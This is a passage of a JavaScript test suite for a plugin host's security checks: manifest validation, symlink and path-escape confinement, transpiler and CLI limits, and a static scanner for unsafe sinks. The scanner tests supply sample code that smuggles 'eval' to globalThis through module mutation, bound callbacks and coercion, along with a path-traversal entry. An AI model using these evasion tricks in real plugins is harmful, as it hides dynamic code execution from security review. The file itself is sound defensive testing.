    const manyDir = path.join(tmpDir, 'many-plugin');
    fs.mkdirSync(path.join(manyDir, 'src'), { recursive: true });
    fs.writeFileSync(path.join(manyDir, 'src', 'index.js'), 'module.exports = () => {};', 'utf8');
    for (let i = 0; i < 257; i += 1) {
      fs.writeFileSync(path.join(manyDir, 'src', `m${i}.js`), 'exports.x = 1;', 'utf8');
    }
    assert.throws(() => snapshotRendererBundleInMemory(manyDir, spec), /ERR_BUNDLE_FILE_LIMIT_EXCEEDED/);
    assert.equal(computeBundleStatVector(manyDir, spec), null);
  } finally {
    fs.rmSync(tmpDir, { recursive: true, force: true });
  }
});

test('TC-V600-12: manifest-validator enforces AddonManifest.v4 rendererBundle static & on-disk confinement rules', () => {
  const tmpDir = makeTempDir('extenra-v6-mv-');
  try {
    const pluginsRoot = path.join(tmpDir, 'plugins');
    const pluginDir = path.join(pluginsRoot, 'com.example.boundary');
    const outsideDir = path.join(tmpDir, 'outside');
    fs.mkdirSync(path.join(pluginDir, 'src'), { recursive: true });
    fs.mkdirSync(path.join(pluginDir, 'main'), { recursive: true });
    fs.mkdirSync(outsideDir, { recursive: true });
    fs.writeFileSync(path.join(pluginDir, 'src', 'index.js'), 'module.exports = () => {};\n', 'utf8');
    fs.writeFileSync(path.join(pluginDir, 'main', 'hook.js'), 'module.exports = () => {};\n', 'utf8');

    // Static schema & semantic rejections
    const badSpecs = [
      [{ entry: { rendererBundle: null } }, /ERR_MANIFEST_SCHEMA_INVALID|ERR_MISSING_RENDERER_ENTRY/],
      [{ entry: { rendererBundle: { rootDir: 'src', entryFile: 'index.js', format: 'esm' } } }, /ERR_MANIFEST_SCHEMA_INVALID/],
      [{ entry: { rendererBundle: { rootDir: 'data', entryFile: 'index.js', format: 'cjs' } } }, /ERR_RENDERER_BUNDLE_OVERLAP_FORBIDDEN/],
      [{ entry: { rendererBundle: { rootDir: 'node_modules', entryFile: 'index.js', format: 'cjs' } } }, /ERR_BUNDLE_UNSAFE_PATH/],
      [{ entry: { rendererBundle: { rootDir: 'src', entryFile: '../escape.js', format: 'cjs' } } }, /ERR_RENDERER_BUNDLE_ENTRY_ESCAPE/],
      [{ entry: { rendererBundle: { rootDir: 'src', entryFile: 'index.ts', format: 'cjs' } } }, /ERR_BUNDLE_UNSAFE_PATH/],
      [{ entry: { rendererBundle: { rootDir: 'src', entryFile: 'index.test.js', format: 'cjs' } } }, /ERR_BUNDLE_UNSAFE_PATH/],
      [{ entry: { rendererBundle: { rootDir: 'src', entryFile: 'index.js', format: 'cjs', excludeDirs: ['*'] } } }, /ERR_BUNDLE_UNSAFE_PATH/],
      [{ entry: { rendererBundle: { rootDir: 'src', entryFile: 'sub/index.js', format: 'cjs', excludeDirs: ['sub'] } } }, /ERR_BUNDLE_UNSAFE_PATH/],
      [
        {
          entry: {
            rendererBundle: {
              rootDir: 'src',
              entryFile: 'index.js',
              format: 'cjs',
              excludeDirs: Array.from({ length: 17 }, (_, i) => `d${i}`),
            },
          },
        },
        /ERR_MANIFEST_SCHEMA_INVALID/,
      ],
      [
        {
          trustLevel: 'trusted',
          capabilities: ['renderer', 'mainHook'],
          entry: {
            rendererBundle: { rootDir: 'src', entryFile: 'index.js', format: 'cjs' },
            mainHookScript: 'src/hook.js',
          },
        },
        /ERR_RENDERER_BUNDLE_OVERLAP_FORBIDDEN/,
      ],
    ];
    for (const [override, expectedRe] of badSpecs) {
      const res = validateAddonManifest(createV4Manifest(override), { checkFilesExist: false });
      assert.equal(res.ok, false, `Expected failure for ${JSON.stringify(override)}`);
      assert.match(res.reason, expectedRe);
    }

    // On-disk confinement checks
    const fsPort = createNodeFileSystemPort();
    const validRes = validateAddonManifest(createV4Manifest(), {
      pluginsRootDir: pluginsRoot,
      checkFilesExist: true,
      fsPort,
    });
    assert.equal(validRes.ok, true);

    // Symlink/junction plugin directory escaping pluginsRootDir fails closed
    const escapedLink = path.join(pluginsRoot, 'com.example.escaped');
    fs.mkdirSync(path.join(outsideDir, 'src'), { recursive: true });
    fs.writeFileSync(path.join(outsideDir, 'src', 'index.js'), 'module.exports = () => {};\n', 'utf8');
    fs.symlinkSync(outsideDir, escapedLink, process.platform === 'win32' ? 'junction' : 'dir');
    const escapeRootRes = validateAddonManifest(createV4Manifest({ pluginId: 'com.example.escaped' }), {
      pluginsRootDir: pluginsRoot,
      checkFilesExist: true,
      fsPort,
    });
    assert.equal(escapeRootRes.ok, false);
    assert.equal(escapeRootRes.reason, 'ERR_BUNDLE_SYMLINK_ESCAPE');

    // Bundle root junction escaping plugin directory fails closed
    const bundleEscDir = path.join(pluginsRoot, 'com.example.bundleesc');
    fs.mkdirSync(bundleEscDir, { recursive: true });
    fs.symlinkSync(path.join(outsideDir, 'src'), path.join(bundleEscDir, 'src'), process.platform === 'win32' ? 'junction' : 'dir');
    const bundleEscRes = validateAddonManifest(createV4Manifest({ pluginId: 'com.example.bundleesc' }), {
      pluginsRootDir: pluginsRoot,
      checkFilesExist: true,
      fsPort,
    });
    assert.equal(bundleEscRes.ok, false);
    assert.equal(bundleEscRes.reason, 'ERR_BUNDLE_SYMLINK_ESCAPE');

    const missingBundleRootRes = validateAddonManifest(
      createV4Manifest({ entry: { rendererBundle: { rootDir: 'missing-src', entryFile: 'index.js', format: 'cjs' } } }),
      { pluginsRootDir: pluginsRoot, checkFilesExist: true, fsPort }
    );
    assert.equal(missingBundleRootRes.ok, false);
    assert.equal(missingBundleRootRes.reason, 'ERR_BUNDLE_ROOT_NOT_FOUND');

    const missingEntryFileRes = validateAddonManifest(
      createV4Manifest({ entry: { rendererBundle: { rootDir: 'src', entryFile: 'absent.js', format: 'cjs' } } }),
      { pluginsRootDir: pluginsRoot, checkFilesExist: true, fsPort }
    );
    assert.equal(missingEntryFileRes.ok, false);
    assert.equal(missingEntryFileRes.reason, 'ERR_BUNDLE_MODULE_NOT_FOUND');
  } finally {
    fs.rmSync(tmpDir, { recursive: true, force: true });
  }
});

test('TC-V600-13: esm-cjs-transpiler, ag-addon CLI options, and test-host mountPlugin/mountPluginDir enforce modular v4 boundaries', async () => {
  const tmpDir = makeTempDir('extenra-v6-sdk-');
  try {
    // 1. ESM transpiler edge cases: export default expression, export default named class/fn, export { a as b }, mutable/mutated export rejections
    const emptyFiles = new Map();
    const exprDef = transpileSingleEsmModule('export default ({ ok: true });', 'a.mjs', emptyFiles, acorn);
    assert.match(exprDef.cjsSource, /exports\.default = \(\{ ok: true \}\);/);

    const namedDef = transpileSingleEsmModule('export default function activate() { return 1; }', 'b.mjs', emptyFiles, acorn);
    assert.match(namedDef.cjsSource, /exports\.default = activate;/);

    const namedList = transpileSingleEsmModule('const alpha = 1;\nexport { alpha as beta };', 'c.mjs', emptyFiles, acorn);
    assert.match(namedList.cjsSource, /exports\.beta = alpha;/);

    assert.throws(
      () => transpileSingleEsmModule('let x = 1; export { x };', 'mut.mjs', emptyFiles, acorn),
      /mutable-or-undeclared-export/
    );
    assert.throws(
      () => transpileSingleEsmModule('function fn() {} fn = 2; export { fn };', 'mut2.mjs', emptyFiles, acorn),
      /mutated-export-binding/
    );

    const cycEsmDir = path.join(tmpDir, 'cyc-esm');
    const cycOutDir = path.join(tmpDir, 'cyc-out');
    fs.mkdirSync(cycEsmDir, { recursive: true });
    fs.writeFileSync(path.join(cycEsmDir, 'a.mjs'), 'import { b } from "./b.mjs"; export const a = b;', 'utf8');
    fs.writeFileSync(path.join(cycEsmDir, 'b.mjs'), 'import { a } from "./a.mjs"; export const b = a;', 'utf8');
    assert.throws(() => transpileEsmTreeToCjsDir(cycEsmDir, cycOutDir, { acorn }), /cyclic-dependency/);

    // 2. ag-addon CLI option validation & --from-esm + mainHookScript packaging
    const projDir = path.join(tmpDir, 'esm-proj');
    fs.mkdirSync(path.join(projDir, 'esm'), { recursive: true });
    fs.mkdirSync(path.join(projDir, 'main'), { recursive: true });
    fs.writeFileSync(path.join(projDir, 'esm', 'helper.mjs'), 'export const LABEL = "from-esm";\n', 'utf8');
    fs.writeFileSync(
      path.join(projDir, 'esm', 'index.mjs'),
      'import { LABEL } from "./helper.mjs";\nexport default function setup(ctx) { ctx.events.emit("esm:ready", { label: LABEL }); }\n',
      'utf8'
    );
    fs.writeFileSync(path.join(projDir, 'main', 'hook.js'), 'module.exports = () => {};\n', 'utf8');
    fs.writeFileSync(
      path.join(projDir, 'addon-manifest.json'),
      JSON.stringify(
        createV4Manifest({
          pluginId: 'com.example.esmproj',
          trustLevel: 'trusted',
          capabilities: ['renderer', 'mainHook'],
          entry: {
            rendererBundle: { rootDir: 'src', entryFile: 'index.js', format: 'cjs' },
            mainHookScript: 'main/hook.js',
          },
        }),
        null,
        2
      ),
      'utf8'
    );

    // Disallowed --from-esm on check, duplicate --from-esm, overlapping --from-esm=dist or --from-esm=src, double-dash positional
    assert.equal(agAddonCli.runSdkCli(['check', '--from-esm', 'esm', projDir]).ok, false);
    assert.equal(agAddonCli.runSdkCli(['build', '--from-esm', 'esm', '--from-esm', 'esm', projDir]).ok, false);
    assert.equal(agAddonCli.runSdkCli(['build', '--from-esm', 'src', projDir]).ok, false);
    assert.equal(agAddonCli.runSdkCli(['build', '--from-esm=dist', projDir]).ok, false);
    assert.equal(agAddonCli.runSdkCli(['init', '--manifest', 'addon-manifest.json', path.join(tmpDir, 'x')]).ok, false);

    const esmPackRes = agAddonCli.runSdkCli(['pack', '--from-esm', 'esm', '--', projDir]);
    assert.equal(esmPackRes.ok, true, `Expected --from-esm pack ok: ${JSON.stringify(esmPackRes.errors)}`);
    assert.ok(esmPackRes.rendererBundleSha256);
    assert.ok(esmPackRes.mainHookBundleSha256);
    assert.equal(fs.existsSync(path.join(projDir, 'dist', 'SHA256SUMS.txt')), true);

    // 3. test-host mountPlugin (factory map & {modules, entryKey}, desktop + remote-web) rejects raw JS string source
    const desktopHost = createTestHost({ surface: 'desktop' });
    await assert.rejects(
      () =>
        desktopHost.mountPlugin(createV4Manifest({ pluginId: 'com.example.rawstr' }), {
          'index.js': 'module.exports = () => {};',
        }),
      /ERR_DYNAMIC_SOURCE_EXECUTION_FORBIDDEN/
    );
    const mountedObj = await desktopHost.mountPlugin(createV4Manifest({ pluginId: 'com.example.obj' }), {
      'helper.js': (_mod, exports) => {
        exports.msg = 'hello-obj';
      },
      'index.js': (mod, _exports, req) => {
        const h = req('./helper');
        mod.exports = (ctx) => {
          ctx.events.emit('obj:ready', { msg: h.msg });
        };
      },
    });
    assert.equal(mountedObj.ok, true);

    const remoteHost = createTestHost({ surface: 'remote-web' });
    const mountedRemote = await remoteHost.mountPlugin(createV4Manifest({ pluginId: 'com.example.remobj' }), {
      entryKey: 'main.js',
      modules: {
        'main.js': (mod) => {
          mod.exports = (ctx) => {
            ctx.events.emit('rem:ready', { ok: true });
          };
        },
      },
    });
    assert.equal(mountedRemote.ok, true);

    // Execution throw propagates cleanly
    await assert.rejects(
      () =>
        desktopHost.mountPlugin(createV4Manifest({ pluginId: 'com.example.boom' }), {
          'index.js': (mod) => {
            mod.exports = () => {
              throw new Error('mount-boom');
            };
          },
        }),
      /mount-boom/
    );

    // mountPluginDir: explicit manifest path, missing manifest, ambiguous manifest, invalid manifest
    const packedDist = path.join(projDir, 'dist');
    const dirMounted = await desktopHost.mountPluginDir(packedDist, { manifest: 'addon-manifest.json' });
    assert.equal(dirMounted.ok, true);
    assert.equal(dirMounted.rendererBundleSha256, esmPackRes.rendererBundleSha256);

    const emptyDir = path.join(tmpDir, 'empty-dir');
    fs.mkdirSync(emptyDir, { recursive: true });
    await assert.rejects(() => desktopHost.mountPluginDir(emptyDir), /ERR_MANIFEST_FILE_NOT_FOUND/);

    const ambigDir = path.join(tmpDir, 'ambig-dir');
    fs.mkdirSync(ambigDir, { recursive: true });
    fs.writeFileSync(path.join(ambigDir, 'addon-manifest.json'), JSON.stringify(createV4Manifest()), 'utf8');
    fs.writeFileSync(path.join(ambigDir, 'addon-manifest.v4.json'), JSON.stringify(createV4Manifest()), 'utf8');
    await assert.rejects(() => desktopHost.mountPluginDir(ambigDir), /ERR_AMBIGUOUS_MANIFEST/);

    const badManDir = path.join(tmpDir, 'bad-man-dir');
    fs.mkdirSync(badManDir, { recursive: true });
    fs.writeFileSync(path.join(badManDir, 'addon-manifest.json'), JSON.stringify({ schemaVersion: 3 }), 'utf8');
    await assert.rejects(() => desktopHost.mountPluginDir(badManDir), /ERR_UNSUPPORTED_MANIFEST_SCHEMA_VERSION/);
  } finally {
    fs.rmSync(tmpDir, { recursive: true, force: true });
  }
});

test('TC-V600-14: analyzeModuleGraph catches cross-module array/global mutation, bound Promise settlers, class arrow/boundCalls, and coercion sinks', () => {
  // 1. Cross-module array index & >48 overflow slot mutation smuggles sink string
  const arrMutRes = analyzeModuleGraph(
    new Map([
      ['store.js', 'exports.list = ["safe"];'],
      ['mutator.js', 'const s = require("./store"); s.list[0] = "eval"; s.list[52] = "Function"; exports.done = true;'],
      ['index.js', 'const s = require("./store"); require("./mutator"); module.exports = () => globalThis[s.list[0]]("1+1");'],
    ]),
    'index.js'
  );
  assert.equal(arrMutRes.ok, false);

  const arrOverflowMutRes = analyzeModuleGraph(
    new Map([
      ['store.js', 'exports.list = ["safe"];'],
      ['mutator.js', 'const s = require("./store"); s.list[52] = "eval"; exports.done = true;'],
      ['index.js', 'const s = require("./store"); require("./mutator"); module.exports = () => globalThis[s.list[52]]("1+1");'],
    ]),
    'index.js'
  );
  assert.equal(arrOverflowMutRes.ok, false);

  // 2. Cross-module globalThis dynamic-key & overflow pollution fails closed
  const dynGlobalRes = analyzeModuleGraph(
    new Map([
      ['pollute.js', 'const k = Math.random() > 0.5 ? "a" : "b"; globalThis[k] = "eval"; exports.ok = 1;'],
      ['index.js', 'require("./pollute"); module.exports = () => globalThis[globalThis.a]("1");'],
    ]),
    'index.js'
  );
  assert.equal(dynGlobalRes.ok, false);

  const manyGlobalKeys = Array.from({ length: 40 }, (_, i) => `globalThis.k${i} = ${i === 38 ? '"eval"' : '"safe"'};`).join('\n');
  const overflowGlobalRes = analyzeModuleGraph(
    new Map([
      ['pollute.js', `${manyGlobalKeys}\nexports.ok = 1;`],
      ['index.js', 'require("./pollute"); module.exports = () => globalThis[globalThis.k38]("1");'],
    ]),
    'index.js'
  );
  assert.equal(overflowGlobalRes.ok, false);

  // 3. Bound Promise executor & bound settler forwarding helpers
  const boundExecRes = agAddonCli.scanUnsafeSinksAst(`
    function execHelper(prefix, resolve) { resolve(prefix + 'val'); }
    new Promise(execHelper.bind(null, 'e')).then((k) => globalThis[k]('1'));
  `);
  assert.equal(boundExecRes.ok, false);

  const boundForwardRes = agAddonCli.scanUnsafeSinksAst(`
    function fwd(prefix, res) { res(prefix + 'al'); }
    new Promise((resolve) => {
      const f = fwd.bind(null, 'ev');
      f(resolve);
    }).then((k) => globalThis[k]('1'));
  `);
  assert.equal(boundForwardRes.ok, false);

  // 4. Class pre-bound arrow & boundCalls property promotion
  const classArrowRes = agAddonCli.scanUnsafeSinksAst(`
    class Smuggler {
      k = 'innerHTML';
      make = ((val) => () => { document.body[this.k] = val; }).bind(null, '<b>x</b>');
      getKey = 'ev'.concat.bind('ev', 'al');
    }
    const inst = new Smuggler();
    inst.make()();
  `);
  assert.equal(classArrowRes.ok, false);

  // 5. Bound toString / valueOf coercion feeding dynamic global sink
  const boundCoerceRes = agAddonCli.scanUnsafeSinksAst(`
    function ret(v) { return v; }
    const trick = { toString: ret.bind(null, 'eval') };
    globalThis[trick + '']('1');
  `);
  assert.equal(boundCoerceRes.ok, false);

  // 6. Saturating boundCalls across multiple distinct tags forces FOLD_OVERFLOW fail-closed
  const manyBoundCalls = [
    'const s = "eval";',
    'let f = s.slice.bind(s, 0);',
    'if (Math.random() > 0.1) f = s.substring.bind(s, 0);',
    'if (Math.random() > 0.2) f = s.substr.bind(s, 0);',
    'if (Math.random() > 0.3) f = s.trim.bind(s);',
    'if (Math.random() > 0.4) f = s.trimStart.bind(s);',
    'if (Math.random() > 0.5) f = s.trimEnd.bind(s);',
    'if (Math.random() > 0.6) f = s.toLowerCase.bind(s);',
    'if (Math.random() > 0.7) f = s.toUpperCase.bind(s);',
    'if (Math.random() > 0.8) f = s.concat.bind(s, "");',
    'if (Math.random() > 0.9) f = s.repeat.bind(s, 1);',
    'globalThis[f()]("1");',
  ].join('\n');
  const boundCallOverflowRes = agAddonCli.scanUnsafeSinksAst(manyBoundCalls);
  assert.equal(boundCallOverflowRes.ok, false);

  // 7. Deep cyclic SCC relay propagates sink string across 20 hops and fails closed
  const cycMods = new Map();
  for (let i = 0; i < 20; i += 1) {
    const next = (i + 1) % 20;
    if (i === 19) {
      cycMods.set(`c${i}.js`, 'const n = require("./c0"); exports.v = n.seed ? "eval" : "safe";');
    } else if (i === 0) {
      cycMods.set(`c${i}.js`, 'const n = require("./c1"); exports.seed = "go"; exports.v = n.v;');
    } else {
      cycMods.set(`c${i}.js`, `const n = require("./c${next}"); exports.v = n.v;`);
    }
  }
  cycMods.set('index.js', 'const c0 = require("./c0"); module.exports = () => globalThis[c0.v]("1");');
  const cyclicGrowingRes = analyzeModuleGraph(cycMods, 'index.js');
  assert.equal(cyclicGrowingRes.ok, false);
});

test('TC-V600-15: verifyRemoteBundleAst validates Promise boot chains, top-level canonical wrappers, and console.warn guards', () => {
  const validReg = `function(defineJs, defineJson) {
    'use strict';
    defineJs("index.js", function(${REMOTE_PARAM_STR}) {
      'use strict';
      module.exports = function(ctx) { ctx.events.emit("ok", {}); };
    });
  }`;

  // 1. Canonical Promise.resolve(rt.bootRemoteWebHost()) variants (.then/.catch) + console.warn missing guard
  const warnThenCb = 'function(res) { if (res && res.ok === false && typeof console !== "undefined" && typeof console.warn === "function") { console.warn("[extenra]", res.reason || "boot failed"); } }';
  const warnCatchCb = 'function(err) { if (typeof console !== "undefined" && typeof console.warn === "function") { console.warn("[extenra]", err && err.message ? err.message : String(err)); } }';
  const promiseBootVariants = [
    `Promise.resolve(rt.bootRemoteWebHost()).then(${warnThenCb}).catch(${warnCatchCb});`,
    `Promise.resolve(rt.bootRemoteWebHost()).catch(${warnCatchCb});`,
    `Promise.resolve(rt.bootRemoteWebHost()).then(${warnThenCb});`,
  ];
  for (const bootStmt of promiseBootVariants) {
    const promiseBootSrc = `
      (function(d) {
        'use strict';
        const rt = typeof globalThis !== 'undefined' ? globalThis.__addonHostRemoteRuntime : null;
        if (!rt || typeof rt.registerAddon !== 'function') {
          if (typeof console !== 'undefined' && typeof console.warn === 'function') { console.warn('[extenra] missing runtime'); }
          return;
        }
        rt.registerAddon(d);
        ${bootStmt}
      })({
        pluginMeta: { pluginId: "com.example.pboot" },
        entryKey: "index.js",
        registerModules: ${validReg}
      });
    `;
    const pBootRes = verifyRemoteBundleAst(promiseBootSrc);
    assert.equal(pBootRes.ok, true, `Expected Promise boot valid (${bootStmt}): ${JSON.stringify(pBootRes.violations)}`);
  }

  // 2. Top-level canonical wrapper without outer IIFE passes when strictly shaped
  const topLevelSrc = `
    'use strict';
    const d = {
      pluginMeta: { pluginId: "com.example.toplvl" },
      entryKey: "index.js",
      registerModules: ${validReg}
    };
    const rt = globalThis.__addonHostRemoteRuntime;
    if (!rt) { return; }
    rt.registerAddon(d);
  `;
  const topRes = verifyRemoteBundleAst(topLevelSrc);
  assert.equal(topRes.ok, true, `Expected top-level canonical wrapper valid: ${JSON.stringify(topRes.violations)}`);

  // 3. Disallowed Promise.then callback fails closed
  const badThenSrc = `
    (function(d) {
      'use strict';
      const rt = globalThis.__addonHostRemoteRuntime;
      if (!rt) { return; }
      rt.registerAddon(d);
      Promise.resolve().then(function() { globalThis.__bad = 1; });
    })({
      pluginMeta: { pluginId: "com.example.badthen" },
      entryKey: "index.js",
      registerModules: ${validReg}
    });
  `;
  const badThenRes = verifyRemoteBundleAst(badThenSrc);
  assert.equal(badThenRes.ok, false);
  assert.ok(badThenRes.violations.some((v) => v.includes('FORBIDDEN_BUNDLE_WRAPPER_STATEMENT')));
});

test('TC-V600-16: ag-addon --from-esm error branches, snapshot excludeDirs/JSON errors, and node-fs-port boundaries fail closed', () => {
  const tmpDir = makeTempDir('extenra-v6-edge-');
  try {
    // 1. node-fs-port non-existent path returns false cleanly
    const fsPort = createNodeFileSystemPort();
    const missingPath = path.join(tmpDir, 'does-not-exist');
    assert.equal(fsPort.existsSync(missingPath), false);
    assert.equal(fsPort.isFileSync(missingPath), false);
    assert.equal(fsPort.isDirectorySync(missingPath), false);
    assert.equal(fsPort.isSymbolicLinkSync(missingPath), false);

    // 2. renderer-bundle-snapshot: excludeDirs respected in both snapshot and statVector; malformed JSON fails closed
    const pluginDir = path.join(tmpDir, 'snap-ex');
    fs.mkdirSync(path.join(pluginDir, 'src', 'ignored-dir'), { recursive: true });
    fs.writeFileSync(path.join(pluginDir, 'src', 'index.js'), 'module.exports = () => {};\n', 'utf8');
    fs.writeFileSync(path.join(pluginDir, 'src', 'ignored-dir', 'broken.json'), '{not-json', 'utf8');
    const exSpec = { rootDir: 'src', entryFile: 'index.js', format: 'cjs', excludeDirs: ['ignored-dir'] };
    const snapEx = snapshotRendererBundleInMemory(pluginDir, exSpec);
    assert.equal(snapEx.fileCount, 1);
    const svEx = computeBundleStatVector(pluginDir, exSpec);
    assert.ok(svEx && typeof svEx.cacheKey === 'string');

    // Without excludeDirs, malformed JSON fails closed
    assert.throws(
      () => snapshotRendererBundleInMemory(pluginDir, { rootDir: 'src', entryFile: 'index.js', format: 'cjs' }),
      /JSON|Unexpected|Expected/
    );

    // 3. ag-addon --from-esm failures: missing esm dir, syntax error in esm, sink violation in esm
    const projDir = path.join(tmpDir, 'esm-err');
    fs.mkdirSync(path.join(projDir, 'esm-bad-syntax'), { recursive: true });
    fs.mkdirSync(path.join(projDir, 'esm-bad-sink'), { recursive: true });
    fs.writeFileSync(path.join(projDir, 'esm-bad-syntax', 'index.mjs'), 'export const = ;', 'utf8');
    fs.writeFileSync(
      path.join(projDir, 'esm-bad-sink', 'index.mjs'),
      'export default function() { document.body.innerHTML = "<b>x</b>"; }\n',
      'utf8'
    );
    fs.writeFileSync(
      path.join(projDir, 'addon-manifest.json'),
      JSON.stringify(createV4Manifest({ pluginId: 'com.example.esmerr' }), null, 2),
      'utf8'
    );

    const missingEsmRes = agAddonCli.runSdkCli(['build', '--from-esm', 'no-such-esm', projDir]);
    assert.equal(missingEsmRes.ok, false);

    const badSyntaxRes = agAddonCli.runSdkCli(['build', '--from-esm', 'esm-bad-syntax', projDir]);
    assert.equal(badSyntaxRes.ok, false);
    assert.equal(badSyntaxRes.reason, 'ERR_SDK_ESM_UNSUPPORTED_SYNTAX');

    const badSinkRes = agAddonCli.runSdkCli(['build', '--from-esm', 'esm-bad-sink', projDir]);
    assert.equal(badSinkRes.ok, false);
  } finally {
    fs.rmSync(tmpDir, { recursive: true, force: true });
  }
});

test('TC-V600-17: stubbed cross-OS FS invariants enforce case collision, non-regular entries, TOCTOU inode swap, manifest realpath guards, and atomic dist rollback', () => {
  const tmpDir = makeTempDir('extenra-v6-stubfs-');
  const origReaddir = fs.readdirSync;
  const origLstat = fs.lstatSync;
  const origRename = fs.renameSync;
  try {
    const pluginDir = path.join(tmpDir, 'p1');
    const srcDir = path.join(pluginDir, 'src');
    fs.mkdirSync(srcDir, { recursive: true });
    fs.writeFileSync(path.join(srcDir, 'index.js'), 'module.exports = () => {};\n', 'utf8');
    const realSrc = fs.realpathSync(srcDir);
    const spec = { rootDir: 'src', entryFile: 'index.js', format: 'cjs' };

    // 1. Simulated POSIX case collision (INDEX.js & index.js) fails closed in both snapshot and statVector
    const realIndexPath = fs.realpathSync(path.join(srcDir, 'index.js'));
    const origRealpath = fs.realpathSync;
    fs.readdirSync = (dir, opts) => {
      if (path.resolve(String(dir)).toLowerCase() === realSrc.toLowerCase()) {
        return [
          { name: 'index.js', isSymbolicLink: () => false },
          { name: 'INDEX.js', isSymbolicLink: () => false },
        ];
      }
      return origReaddir.call(fs, dir, opts);
    };
    Reflect.set(fs, 'lstatSync', (p, opts) => {
      if (path.basename(String(p)) === 'INDEX.js') return origLstat.call(fs, realIndexPath, opts);
      return origLstat.call(fs, p, opts);
    });
    fs.realpathSync = (p, opts) => {
      if (path.basename(String(p)) === 'INDEX.js') return realIndexPath;
      return origRealpath.call(fs, p, opts);
    };
    try {
      assert.throws(() => snapshotRendererBundleInMemory(pluginDir, spec), /ERR_RENDERER_BUNDLE_CASE_COLLISION/);
      assert.equal(computeBundleStatVector(pluginDir, spec), null);
    } finally {
      Reflect.set(fs, 'lstatSync', origLstat);
      fs.realpathSync = origRealpath;
    }

    // 2. Simulated unsafe segment name (trailing dot) fails closed in both snapshot and statVector
    fs.readdirSync = (dir, opts) => {
      if (path.resolve(String(dir)).toLowerCase() === realSrc.toLowerCase()) {
        return [{ name: 'bad.', isSymbolicLink: () => false }];
      }
      return origReaddir.call(fs, dir, opts);
    };
    assert.throws(() => snapshotRendererBundleInMemory(pluginDir, spec), /ERR_BUNDLE_UNSAFE_PATH/);
    assert.equal(computeBundleStatVector(pluginDir, spec), null);

    // 3. Simulated EACCES readdirSync failure makes computeBundleStatVector return null
    fs.readdirSync = (dir, opts) => {
      if (path.resolve(String(dir)).toLowerCase() === realSrc.toLowerCase()) {
        const err = new Error('EACCES');
        err.code = 'EACCES';
        throw err;
      }
      return origReaddir.call(fs, dir, opts);
    };
    assert.equal(computeBundleStatVector(pluginDir, spec), null);
    fs.readdirSync = origReaddir;

    // 4. Simulated non-regular FIFO/socket entry fails closed in both snapshot and statVector
    const realIndex = fs.realpathSync(path.join(srcDir, 'index.js'));
    Reflect.set(fs, 'lstatSync', (p, opts) => {
      if (path.resolve(String(p)).toLowerCase() === realIndex.toLowerCase()) {
        return {
          dev: 1n,
          ino: 99n,
          nlink: 1n,
          size: 0n,
          mtimeNs: 1n,
          ctimeNs: 1n,
          isSymbolicLink: () => false,
          isDirectory: () => false,
          isFile: () => false,
        };
      }
      return origLstat.call(fs, p, opts);
    });
    assert.throws(() => snapshotRendererBundleInMemory(pluginDir, spec), /ERR_BUNDLE_SYMLINK_ESCAPE/);
    assert.equal(computeBundleStatVector(pluginDir, spec), null);

    // 5. Simulated TOCTOU inode swap between initial lstat and verifyEntryConfinement lstat fails closed
    let idxStatCalls = 0;
    Reflect.set(fs, 'lstatSync', (p, opts) => {
      const st = origLstat.call(fs, p, opts);
      if (path.resolve(String(p)).toLowerCase() === realIndex.toLowerCase()) {
        idxStatCalls += 1;
        if (idxStatCalls >= 2) {
          return {
            ...st,
            dev: st.dev,
            ino: (typeof st.ino === 'bigint' ? st.ino + 777n : st.ino + 777),
            nlink: st.nlink,
            size: st.size,
            isSymbolicLink: () => false,
            isDirectory: () => false,
            isFile: () => true,
          };
        }
      }
      return st;
    });
    assert.throws(() => snapshotRendererBundleInMemory(pluginDir, spec), /ERR_BUNDLE_SYMLINK_ESCAPE/);
    Reflect.set(fs, 'lstatSync', origLstat);

    // 6. manifest-validator fsPort DI stubs: realpath failure, entry escape, data overlap, mainHook overlap
    const basePort = createNodeFileSystemPort();
    const pluginsRoot = path.join(tmpDir, 'mv-plugins');
    const mvPlug = path.join(pluginsRoot, 'com.example.boundary');
    fs.mkdirSync(path.join(mvPlug, 'src'), { recursive: true });
    fs.mkdirSync(path.join(mvPlug, 'main'), { recursive: true });
    fs.writeFileSync(path.join(mvPlug, 'src', 'index.js'), 'module.exports = () => {};', 'utf8');
    fs.writeFileSync(path.join(mvPlug, 'main', 'hook.js'), 'module.exports = () => {};', 'utf8');

    const realpathFailPort = Object.freeze({
      ...basePort,
      realpathSync: () => {
        throw new Error('EACCES');
      },
    });
    const rpFailRes = validateAddonManifest(createV4Manifest(), {
      pluginsRootDir: pluginsRoot,
      checkFilesExist: true,
      fsPort: realpathFailPort,
    });
    assert.equal(rpFailRes.ok, false);
    assert.equal(rpFailRes.reason, 'ERR_ENTRY_REALPATH_FAILED');

    const entryEscapePort = Object.freeze({
      ...basePort,
      realpathSync: (p) => {
        if (String(p).endsWith('index.js')) return path.join(tmpDir, 'escaped-entry.js');
        return basePort.realpathSync(p);
      },
    });
    const entryEscRes = validateAddonManifest(createV4Manifest(), {
      pluginsRootDir: pluginsRoot,
      checkFilesExist: true,
      fsPort: entryEscapePort,
    });
    assert.equal(entryEscRes.ok, false);
    assert.equal(entryEscRes.reason, 'ERR_RENDERER_BUNDLE_ENTRY_ESCAPE');

    const dataOverlapPort = Object.freeze({
      ...basePort,
      realpathSync: (p) => {
        if (path.resolve(String(p)).toLowerCase() === path.resolve(mvPlug, 'src').toLowerCase()) {
          return path.join(basePort.realpathSync(mvPlug), 'data');
        }
        return basePort.realpathSync(p);
      },
    });
    const dataOvRes = validateAddonManifest(createV4Manifest(), {
      pluginsRootDir: pluginsRoot,
      checkFilesExist: true,
      fsPort: dataOverlapPort,
    });
    assert.equal(dataOvRes.ok, false);
    assert.equal(dataOvRes.reason, 'ERR_RENDERER_BUNDLE_OVERLAP_FORBIDDEN');

    const mhOverlapPort = Object.freeze({
      ...basePort,
      realpathSync: (p) => {
        if (String(p).endsWith('hook.js')) {
          return path.join(basePort.realpathSync(path.join(mvPlug, 'src')), 'hook.js');
        }
        return basePort.realpathSync(p);
      },
    });
    const mhOvRes = validateAddonManifest(
      createV4Manifest({
        trustLevel: 'trusted',
        capabilities: ['renderer', 'mainHook'],
        entry: {
          rendererBundle: { rootDir: 'src', entryFile: 'index.js', format: 'cjs' },
          mainHookScript: 'main/hook.js',
        },
      }),
      { pluginsRootDir: pluginsRoot, checkFilesExist: true, fsPort: mhOverlapPort }
    );
    assert.equal(mhOvRes.ok, false);
    assert.equal(mhOvRes.reason, 'ERR_RENDERER_BUNDLE_OVERLAP_FORBIDDEN');

